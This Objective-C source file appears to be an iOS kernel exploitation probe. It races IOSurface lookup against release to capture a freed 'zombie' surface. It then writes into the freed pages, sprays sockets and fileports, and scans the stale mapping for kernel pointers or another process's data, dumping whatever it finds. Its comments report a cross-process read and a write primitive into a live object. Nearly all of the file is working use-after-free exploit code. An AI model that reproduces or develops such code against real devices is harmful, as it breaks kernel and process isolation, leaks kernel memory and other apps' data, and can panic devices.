//
//  P194ZombieHunt.m — hold one zombie IOSurface and hunt kernel content (note 296 §57).
//
//  Device law from p193's ten runs (iPhone 12 23F77 + iPhone 17 24C65):
//  IOSurfaceLookup of a JUST-RELEASED sid can hand back the freed object
//  (GetID==sid, allocSize correct) whose backing pages are already freed
//  and read as ZERO through the still-valid user mapping — the zombie
//  window, on BOTH SKUs, at ~7% of successful fetches, and ONLY under
//  true concurrency (v1's sequential loop proved this: 400k tries, every
//  lookup NULL — a sequential lookup can never be in-flight inside the
//  free, because CFRelease finishes the table removal first).
//
//  THIS PROBE (one tap, PANIC-POSSIBLE — a marker write into freed pages
//  can corrupt a future kernel allocation):
//    S1 (threaded capture): p193's two threads — R1 fetch racer (lookup
//        of the just-published, just-released sid; fault-guarded q0 read;
//        divergence => capture: HOLD the reference, stop the world) and
//        R2 churn (create/fill/publish/CFRelease). Up to 3 attempts of
//        8 s. Then DISCRIMINATE: one marker qword write through the
//        mapping; a fresh Lookup(sid) that does NOT show the marker =
//        the write landed in freed pages = ZOMBIE CONFIRMED (a recycled
//        live surface WOULD show it).
//    S2 (hunt, zombie held): baseline scan of the 0x4000 mapping; then
//        kernel-allocation churn rounds (socket + fileport spray — no
//        own-surface churn, it would confound) and a re-scan each round.
//        Any qword that becomes non-zero is freed-page-reuse content:
//        classified kernel-band (image/heap/map) and guest magic 0x4B1D.
//    S3 (verdict): first kernel-band qword or guest magic = the receipt,
//        with a 64-byte window dumped around it. All-zero = honest
//        negative.
//
//  Writes are limited to the single marker qword. hasKread stays NO
//  (kread32 gate). Panic = receipt (.ips FIRST).
//
//  SELF-ARMING: the tap is the deliberate act. Documents/p194_noarm.txt
//  reverts to the manual arm law (then p194_arm.txt is required).
//

#import "P194ZombieHunt.h"
#import "LabDeviceProfile.h"
#import "LabLocalTime.h"

#import <Foundation/Foundation.h>
#import <dlfcn.h>
#import <fcntl.h>
#import <mach/mach.h>
#import <mach-o/dyld.h>
#import <pthread.h>
#import <signal.h>
#import <setjmp.h>
#import <stdatomic.h>
#import <stdlib.h>
#import <string.h>
#import <spawn.h>
#import <sys/socket.h>
#import <sys/wait.h>
#import <time.h>
#import <unistd.h>
extern char **environ;

#define P194_BUILD   @"p194-zombiehunt-v10-proofdump"
#define P194_ATTEMPTS 3
#define P194_SECONDS  10
#define P194_RACERS    4
#define P194_ROUNDS   8
#define P194_SOCKETS  2048

/* v4: per-thread guards — the v2/v3 single static jmp_buf was fine with one
   racer but is UB with 4 (a fault in one thread longjmps another's context). */
static __thread sigjmp_buf p194_jmp;
static __thread volatile int p194_in = 0;
static void p194_fault(int sig) {
    if (p194_in) { p194_in = 0; siglongjmp(p194_jmp, sig); }
    signal(sig, SIG_DFL); raise(sig);
}
static void p194_guards(void) {
    signal(SIGTRAP, p194_fault); signal(SIGSEGV, p194_fault);
    signal(SIGBUS, p194_fault);  signal(SIGILL, p194_fault);
}

typedef void *(*p194_create_t)(CFDictionaryRef);
typedef uint32_t (*p194_getid_t)(void *);
typedef void *(*p194_lookup_t)(uint32_t);
typedef void *(*p194_base_t)(void *);
typedef size_t (*p194_allocsz_t)(void *);
typedef kern_return_t (*p194_fileport_t)(int, mach_port_t *);

static p194_create_t  p194_sfCreate;
static p194_getid_t   p194_sfGetID;
static p194_lookup_t  p194_sfLookup;
static p194_base_t    p194_sfBase;
static p194_allocsz_t p194_sfAllocSz;
static p194_fileport_t p194_fileport;

static CFDictionaryRef p194_surf_dict(void) {
    int32_t w = 64, h = 64, bpe = 4, bpr = w * 4, as = w * h * 4; /* 0x4000 */
    const int32_t vv[5] = { w, h, bpe, bpr, as };
    const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
        CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
        CFSTR("IOSurfaceAllocSize") };
    CFNumberRef n[5];
    for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
    CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
        &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
    for (int i = 0; i < 5; i++) CFRelease(n[i]);
    return d;
}

static uint64_t p194_magic(uint32_t sid) {
    return 0xC194000000000000ull | (uint64_t)sid | ((uint64_t)sid << 24);
}

#define P194_MARKER 0xDEADBEEFCAFEF00Dull
#define P194_GUEST_U16 0x4B1D   /* the guest-hold tile (LE 1d 4b repeating) */

static int p194_band(uint64_t q) {
    uint64_t hi = q >> 32;
    if (hi == 0xfffffe00) return 1;                                  /* kernel image */
    if (hi >= 0xffffffe0 && hi <= 0xffffffee) return 2;              /* kernel heap */
    if ((q >> 36) == 0xfffffff) return 3;                            /* kernel map */
    return 0;
}

/* read one guarded qword; returns 1 on fault */
static int p194_rq(volatile uint64_t *p, uint64_t *out) {
    if (sigsetjmp(p194_jmp, 1) == 0) {
        p194_in = 1;
        *out = *p;
        p194_in = 0;
        return 0;
    }
    p194_in = 0;
    return 1;
}

struct p194_shared {
    atomic_bool stop;
    atomic_uint hot_sid;
    atomic_ulong lookups, nulls, intact;
    void *held;            /* the captured divergent surface, ref HELD */
    uint32_t zsid;
    void *zbase;
    uint64_t dump[8];
    uint32_t z_rt;
};

static void *p194_r1(void *u) {
    /* the fetch racer: only TRUE CONCURRENCY opens the window (the v1
       sequential loop proved it — every lookup returned NULL). */
    struct p194_shared *s = (struct p194_shared *)u;
    while (!atomic_load(&s->stop)) {
        uint32_t sid = atomic_load(&s->hot_sid);
        if (!sid) { atomic_fetch_add(&s->nulls, 1); continue; }
        void *f = p194_sfLookup(sid);
        if (!f) { atomic_fetch_add(&s->nulls, 1); continue; }
        atomic_fetch_add(&s->lookups, 1);
        void *fb = p194_sfBase(f);
        uint64_t q0 = 0;
        if (!fb || p194_rq((volatile uint64_t *)fb, &q0) != 0) { CFRelease(f); continue; }
        if (q0 == p194_magic(sid)) { atomic_fetch_add(&s->intact, 1); CFRelease(f); continue; }
        /* v3 SETTLE FILTER: the v2.5 runs showed 6/6 captures were mid-fill
           recycles — R2's NEXT create reusing the id before its fill lands.
           Those self-heal: within ~tens of us q0 becomes magic(sid). A true
           zombie (freed object handed back) stays zero/foreign. Spin briefly
           and only capture the STABLE divergence. */
        {
            int healed = 0;
            for (int spin = 0; spin < 2000 && !atomic_load(&s->stop); spin++) {
                uint64_t q = 0;
                if (p194_rq((volatile uint64_t *)fb, &q) != 0) break;
                if (q == p194_magic(sid)) { healed = 1; break; }
            }
            if (healed) { atomic_fetch_add(&s->intact, 1); CFRelease(f); continue; }
        }
        /* STABLE divergence: capture, hold the reference, stop the world */
        volatile uint64_t *w = (volatile uint64_t *)fb;
        for (int k = 0; k < 8; k++) s->dump[k] = w[k];
        s->z_rt = p194_sfGetID ? p194_sfGetID(f) : sid;
        s->zsid = sid; s->zbase = fb; s->held = f;   /* NOT released */
        atomic_store(&s->stop, true);
        return NULL;
    }
    return NULL;
}

static void *p194_r2(void *u) {
    struct p194_shared *s = (struct p194_shared *)u;
    CFDictionaryRef d = p194_surf_dict();
    while (!atomic_load(&s->stop)) {
        void *v = p194_sfCreate(d);
        if (!v) continue;
        uint32_t sid = p194_sfGetID(v);
        void *b = p194_sfBase(v);
        if (b) {
            volatile uint64_t *w = (volatile uint64_t *)b;
            uint64_t m = p194_magic(sid);
            for (int k = 0; k < 8; k++) w[k] = m;
        }
        if (sid) atomic_store(&s->hot_sid, sid);   /* publish, then drop the last ref */
        CFRelease(v);
    }
    if (d) CFRelease(d);
    return NULL;
}

@implementation P194ZombieHunt

/* v2.5 THE CHILD GUEST: the tap spawns OUR OWN BINARY as a second process
   with --p194-guest; the child churns 0x4B1D-tiled 0x4000 surfaces in its
   OWN task (own address space, own IOSurfaceClient) for ~2 minutes, then
   exits. No second install, no manual coordination: one install, one tap.
   This runs in the app init BEFORE any UI — the SpawnAttrsProbe --sb-child
   pattern, applied to the guest role. */
+ (void)runChildIfNeeded {
    NSArray *a = [[NSProcessInfo processInfo] arguments];
    if (![a containsObject:@"--p194-guest"]) return;
    /* child body: resolve, churn, exit */
    void *(*cr)(CFDictionaryRef) = (void *(*)(CFDictionaryRef))dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    uint32_t (*gi)(void *) = (uint32_t (*)(void *))dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    void *(*ba)(void *) = (void *(*)(void *))dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    if (cr && ba) {
        int32_t w = 64, h = 64, bpe = 4, bpr = w * 4, as = w * h * 4;
        const int32_t vv[5] = { w, h, bpe, bpr, as };
        const void *keys[5] = { CFSTR("IOSurfaceWidth"), CFSTR("IOSurfaceHeight"),
            CFSTR("IOSurfaceBytesPerElement"), CFSTR("IOSurfaceBytesPerRow"),
            CFSTR("IOSurfaceAllocSize") };
        CFNumberRef n[5];
        for (int i = 0; i < 5; i++) n[i] = CFNumberCreate(NULL, kCFNumberSInt32Type, &vv[i]);
        CFDictionaryRef d = CFDictionaryCreate(NULL, keys, (const void **)n, 5,
            &kCFTypeDictionaryKeyCallBacks, &kCFTypeDictionaryValueCallBacks);
        for (int i = 0; i < 5; i++) CFRelease(n[i]);
        time_t deadline = time(NULL) + 120;
        uint64_t made = 0;
        while (time(NULL) < deadline) {
            void *v = cr(d);
            if (!v) { usleep(1000); continue; }
            void *b = ba(v);
            if (b) {
                volatile uint16_t *u = (volatile uint16_t *)b;
                for (size_t k = 0; k < 0x4000 / 2; k++) u[k] = 0x4B1D;  /* fill the WHOLE page */
            }
            (void)gi;
            made++;
            CFRelease(v);   /* the whole point: another task's create/free churn */
        }
        (void)made;
        if (d) CFRelease(d);
    }
    _exit(0);
}

static pid_t p194_spawn_guest(void) {
    char exe[1024];
    uint32_t sz = sizeof exe;
    if (_NSGetExecutablePath(exe, &sz) != 0) return -1;
    char *argv[] = { exe, (char *)"--p194-guest", NULL };
    pid_t pid = -1;
    posix_spawnattr_t attr;
    posix_spawnattr_init(&attr);
    int rc = posix_spawn(&pid, exe, NULL, &attr, argv, environ);
    posix_spawnattr_destroy(&attr);
    if (rc != 0) return -rc;
    return pid;
}

+ (NSString *)tap {
    NSMutableString *log = [NSMutableString string];
    NSString *docs = NSSearchPathForDirectoriesInDomains(
        NSDocumentDirectory, NSUserDomainMask, YES).firstObject;
    NSString *logPath = [docs stringByAppendingPathComponent:@"p194_zombie_log.txt"];
    int lfd = open(logPath.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    void (^L)(NSString *) = ^(NSString *s) {
        [log appendString:s]; [log appendString:@"\n"];
        if (lfd >= 0) { const char *c = s.UTF8String; write(lfd, c, strlen(c)); write(lfd, "\n", 1); fcntl(lfd, F_FULLFSYNC); }
    };
    p194_guards();

    L([NSString stringWithFormat:@"=== p194 session %@ BUILD %@ ===",
       LabLocalMilitaryNow() ?: @"?", P194_BUILD]);
    L([NSString stringWithFormat:@"machine %@  os %@", [LabDeviceProfile machine] ?: @"?",
       [LabDeviceProfile osversion] ?: @"?"]);
    L(@"ZOMBIE HUNT v2 (threaded — v1 proved the window needs true concurrency): "
      @"capture a divergent fetch under race, confirm with a marker write a fresh "
      @"lookup cannot see, then read the freed pages while kernel allocations churn.");
    L(@"[!] TWO DEATH CLASSES NOW KNOWN: kernel panic (receipt, .ips first) and the "
      @"UNCATCHABLE CODESIGNING kill when a racer reads a decommitted freed page "
      @"(12:49:06 receipt — expected on this lane; pull the .ips, force-quit, re-roll). "
      @"One tap per force-quit.");

    NSString *armPath = [docs stringByAppendingPathComponent:@"p194_noarm.txt"];
    if ([[NSFileManager defaultManager] fileExistsAtPath:armPath]) {
        NSString *armFile = [docs stringByAppendingPathComponent:@"p194_arm.txt"];
        if (![[NSFileManager defaultManager] fileExistsAtPath:armFile]) {
            L(@"[arm] kill switch present and no p194_arm.txt — MANUAL ARM LAW: "
              @"create Documents/p194_arm.txt and re-tap.");
            if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
            return log;
        }
    }
    L(@"[arm] SELF-ARMED (kill switch p194_noarm.txt absent — the tap is the deliberate act).");

    p194_sfCreate  = (p194_create_t)dlsym(RTLD_DEFAULT, "IOSurfaceCreate");
    p194_sfGetID   = (p194_getid_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetID");
    p194_sfLookup  = (p194_lookup_t)dlsym(RTLD_DEFAULT, "IOSurfaceLookup");
    p194_sfBase    = (p194_base_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetBaseAddress");
    p194_sfAllocSz = (p194_allocsz_t)dlsym(RTLD_DEFAULT, "IOSurfaceGetAllocSize");
    p194_fileport  = (p194_fileport_t)dlsym(RTLD_DEFAULT, "fileport_makeport");
    L([NSString stringWithFormat:@"dlsym: create=%d getid=%d lookup=%d base=%d allocsz=%d fileport=%d",
       p194_sfCreate != NULL, p194_sfGetID != NULL, p194_sfLookup != NULL,
       p194_sfBase != NULL, p194_sfAllocSz != NULL, p194_fileport != NULL]);
    if (!p194_sfCreate || !p194_sfGetID || !p194_sfLookup || !p194_sfBase) {
        L(@"STOP: symbol resolution failed");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S1: threaded capture + discriminate (up to P194_ATTEMPTS races) ---- */
    pid_t guest = p194_spawn_guest();
    L([NSString stringWithFormat:@"guest child: %@ (posix_spawn rc=%d) — if FAILED this is the sandbox exec denial "
       @"(the 28951 law: apps cannot exec on these trains); the guest-magic detector stays armed for a real "
       @"foreground guest (e.g. the Camera app) instead",
       guest > 0 ? [NSString stringWithFormat:@"SPAWNED pid %d", (int)guest] : @"spawn FAILED",
       guest > 0 ? 0 : -(int)guest]);
    void *zombie = NULL; uint32_t zsid = 0; void *zbase = NULL;
    uint64_t foreignDump[8] = {0};
    uint32_t z_rt = 0, z_sz = 0;
    for (int att = 0; att < P194_ATTEMPTS && !zombie; att++) {
        struct p194_shared *sh = calloc(1, sizeof *sh);
        atomic_store(&sh->stop, false);
        L([NSString stringWithFormat:@"--- S1 attempt %d/%d: threaded race, %d s ---",
           att + 1, P194_ATTEMPTS, P194_SECONDS]);
        pthread_t t1[P194_RACERS], t2, t3;
        pthread_attr_t ra, ca;
        pthread_attr_init(&ra);
        pthread_attr_set_qos_class_np(&ra, QOS_CLASS_UTILITY, 0);        /* racers demoted */
        pthread_attr_init(&ca);
        pthread_attr_set_qos_class_np(&ca, QOS_CLASS_USER_INITIATED, 0); /* churn promoted */
        for (int i = 0; i < P194_RACERS; i++) pthread_create(&t1[i], &ra, p194_r1, sh);
        pthread_create(&t2, &ca, p194_r2, sh);
        /* v4 tenant-bias: a second churn thread narrows the decommitted-page
           gap (the 12:49:06 receipt: the racer read a page the kernel had
           taken back but no tenant had re-taken yet — dense create/free
           turnover biases reads onto LIVE tenant pages instead). */
        pthread_create(&t3, &ca, p194_r2, sh);
        time_t deadline = time(NULL) + P194_SECONDS;
        while (time(NULL) < deadline && !atomic_load(&sh->stop)) usleep(20000);
        atomic_store(&sh->stop, true);
        for (int i = 0; i < P194_RACERS; i++) pthread_join(t1[i], NULL);
        pthread_join(t2, NULL); pthread_join(t3, NULL);
        L([NSString stringWithFormat:@"  racer: lookups=%llu nulls=%llu intact=%llu captured=%s",
           (unsigned long long)atomic_load(&sh->lookups),
           (unsigned long long)atomic_load(&sh->nulls),
           (unsigned long long)atomic_load(&sh->intact),
           sh->held ? "YES" : "no"]);
        if (!sh->held) { free(sh); continue; }

        /* discriminate: one marker write; a live recycled surface shows it */
        void *f = sh->held;
        uint32_t sid = sh->zsid;
        void *fb = sh->zbase;
        memcpy(foreignDump, sh->dump, sizeof foreignDump);
        z_rt = sh->z_rt;
        z_sz = p194_sfAllocSz ? (uint32_t)p194_sfAllocSz(f) : 0;
        free(sh);
        volatile uint64_t *w = (volatile uint64_t *)fb;
        *w = P194_MARKER;
        __sync_synchronize();
        void *f2 = p194_sfLookup(sid);
        uint64_t q2 = 0; int live = 0; void *b2 = NULL;
        if (f2) {
            b2 = p194_sfBase(f2);
            if (b2 && p194_rq((volatile uint64_t *)b2, &q2) == 0 && q2 == P194_MARKER)
                live = 1;
            CFRelease(f2);
        }
        if (live && b2 == fb) {
            L(@"  discriminated: SAME-OBJECT RECYCLE (fresh base == captured base)");
            L(@"  the stable divergent content at capture (first 8 of the page):");
            int anyForeign = 0;
            for (int k = 0; k < 8; k++) {
                int lab = foreignDump[k] == 0 ? 1 :
                          p194_band(foreignDump[k]) ? 2 :
                          foreignDump[k] == P194_MARKER ? 3 :
                          ((foreignDump[k] >> 48) == 0xc193) ? 4 :
                          ((foreignDump[k] >> 48) == 0xc194) ? 5 : 0;
                if (lab == 0) anyForeign = 1;
                L([NSString stringWithFormat:@"    +0x%02x 0x%016llx %@", k * 8,
                   (unsigned long long)foreignDump[k],
                   lab == 0 ? @"   <-- UNLABELED — potential foreign tenant content" :
                   lab == 1 ? @"   <-- zero (fill gap)" :
                   lab == 2 ? @"   <-- kernel-band" :
                   lab == 3 ? @"   <-- OUR leftover marker" :
                   lab == 4 ? @"   <-- p193-family tracer" :
                   @"   <-- p194-family magic"]);
            }
            if (anyForeign) {
                /* v10 PROOF DUMP: foreign content deserves the whole page —
                   64 qwords in the log + the full 16K to a sidecar bin for
                   offline identification (recognizable tiles/UI/text would
                   attribute the tenant; pixel structure alone is evidence). */
                L(@"  *** FOREIGN CONTENT — proof dump (64 qwords + full page sidecar) ***");
                uint64_t wide[64];
                volatile uint64_t *wp = (volatile uint64_t *)fb;
                for (int k = 0; k < 64; k++) wide[k] = wp[k];
                for (int k = 0; k < 64; k += 4)
                    L([NSString stringWithFormat:@"    +0x%03x  %016llx %016llx %016llx %016llx",
                       k * 8, (unsigned long long)wide[k], (unsigned long long)wide[k+1],
                       (unsigned long long)wide[k+2], (unsigned long long)wide[k+3]]);
                NSString *side = [docs stringByAppendingPathComponent:
                    [NSString stringWithFormat:@"p194_capture_%u.bin", sid]];
                int sfd = open(side.UTF8String, O_CREAT | O_WRONLY | O_TRUNC, 0644);
                if (sfd >= 0) {
                    ssize_t w = write(sfd, fb, 0x4000);
                    fcntl(sfd, F_FULLFSYNC); close(sfd);
                    L([NSString stringWithFormat:@"  full 0x4000 page -> Documents/p194_capture_%u.bin (%ld bytes)",
                       sid, (long)w]);
                }
            }
            CFRelease(f);
            continue;
        }
        if (live && b2 != fb) {
            /* v5: THE DISCRIMINATOR'S BLIND SPOT FIXED. The marker written
               through the CAPTURED object's mapping is visible at a DIFFERENT
               object's userland base: two IOSurface objects alias one
               physical page. The captured object is a zombie whose pages
               were re-taken by the next surface — our write-through landed
               in a LIVE object. That is the stale-mapping write primitive. */
            L([NSString stringWithFormat:@"  REBIND RECEIPT: marker written through captured base %p "
               @"is VISIBLE at a DIFFERENT object's base %p (sid %u) — two objects, one physical page. "
               @"Write-through-stale-mapping into a live object demonstrated.",
               fb, b2, sid]);
            uint64_t za[8], zb[8];
            volatile uint64_t *wa = (volatile uint64_t *)fb;
            volatile uint64_t *wb = (volatile uint64_t *)b2;
            for (int k = 0; k < 8; k++) { za[k] = wa[k]; zb[k] = wb[k]; }
            L(@"  both mappings, 8 qwords (should mirror):");
            for (int k = 0; k < 8; k++)
                L([NSString stringWithFormat:@"    +0x%02x  captured 0x%016llx   fresh 0x%016llx",
                   k * 8, (unsigned long long)za[k], (unsigned long long)zb[k]]);
            /* keep the zombie held and run the hunt — the content chance is live */
            zombie = f; zsid = sid; zbase = fb;
            break;
        }
        zombie = f; zsid = sid; zbase = fb;
        L([NSString stringWithFormat:@"  ZOMBIE CONFIRMED sid=%u (GetID=%u allocSize=%u): "
           @"the marker write is invisible to a fresh lookup — the mapping covers freed pages",
           sid, z_rt, z_sz]);
        L(@"  the divergent read at capture, 8 qwords through the mapping:");
        for (int k = 0; k < 8; k++)
            L([NSString stringWithFormat:@"    +0x%02x 0x%016llx%@", k * 8,
               (unsigned long long)foreignDump[k],
               p194_band(foreignDump[k]) ? @"   <-- kernel-band" : @""]);
    }
    if (!zombie) {
        L(@"no zombie captured this tap — honest negative; re-tap re-rolls it.");
        if (guest > 0) { kill(guest, SIGKILL); waitpid(guest, NULL, 0); }
        L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
        if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
        return log;
    }

    /* ---- S2: the hunt ---- */
    L([NSString stringWithFormat:@"--- S2: hunt (zombie sid=%u held; %d churn rounds) ---", zsid, P194_ROUNDS]);
    {
        uint64_t q = 0;
        int base_nz = 0;
        for (size_t off = 0; off < 0x4000; off += 8) {
            if (p194_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) == 0 && q) base_nz++;
        }
        L([NSString stringWithFormat:@"baseline non-zero qwords in the zombie mapping: %d / 512", base_nz]);
    }
    int receipt = 0;
    for (int r = 0; r < P194_ROUNDS && !receipt; r++) {
        int sockOK = 0;
        for (int i = 0; i < P194_SOCKETS; i++) {
            int fd = socket(AF_INET6, SOCK_DGRAM, 0);
            if (fd < 0) continue;
            mach_port_t fp = MACH_PORT_NULL;
            if (p194_fileport) (void)p194_fileport(fd, &fp);
            if (fp != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), fp);
            close(fd);
            sockOK++;
        }
        int nz = 0, band = 0, guest = 0;
        uint64_t firstQ = 0; size_t firstOff = 0;
        for (size_t off = 0; off < 0x4000; off += 8) {
            uint64_t q = 0;
            if (p194_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) != 0 || !q) continue;
            nz++;
            if (!firstQ) { firstQ = q; firstOff = off; }
            if (p194_band(q)) band++;
            const uint16_t *u16p = (const uint16_t *)((uint8_t *)zbase + off);
            if (u16p[0] == P194_GUEST_U16 && u16p[1] == P194_GUEST_U16) guest++;
        }
        L([NSString stringWithFormat:@"round %d: churn=%d sockets; mapping now non-zero=%d kernel-band=%d guest-magic=%d",
           r, sockOK, nz, band, guest]);
        if (band || guest) {
            receipt = 1;
            L(@"=== RECEIPT: freed-page reuse read through the stale mapping ===");
            L([NSString stringWithFormat:@"  first non-zero qword at +0x%03zx = 0x%016llx",
               firstOff, (unsigned long long)firstQ]);
            size_t w0 = firstOff > 0x20 ? firstOff - 0x20 : 0;
            for (size_t off = w0; off < w0 + 0x40 && off < 0x4000; off += 8) {
                uint64_t q = 0;
                if (p194_rq((volatile uint64_t *)((uint8_t *)zbase + off), &q) == 0)
                    L([NSString stringWithFormat:@"    +0x%03zx 0x%016llx%@", off,
                       (unsigned long long)q, p194_band(q) ? @"   <-- kernel-band" : @""]);
            }
            L(band ? @"  kernel-band values = freed-page reuse by a kernel allocation read "
                    @"through the zombie mapping — leak-class receipt (NOT hasKread; "
                    @"kread32 gate)."
                  : @"  guest magic in the zombie mapping = CROSS-PROCESS READ receipt "
                    @"(another process's surface content through our stale mapping).");
        }
    }
    if (!receipt)
        L(@"all rounds stayed zero — the freed pages were not re-taken by anything "
          @"readable this tap. Honest negative; re-tap re-rolls.");

    CFRelease(zombie);
    if (guest > 0) { kill(guest, SIGKILL); waitpid(guest, NULL, 0); }
    L(@"hasKread=NO. Panic = receipt (pull the .ips before re-tap).");
    if (lfd >= 0) { fcntl(lfd, F_FULLFSYNC); close(lfd); }
    return log;
}

@end
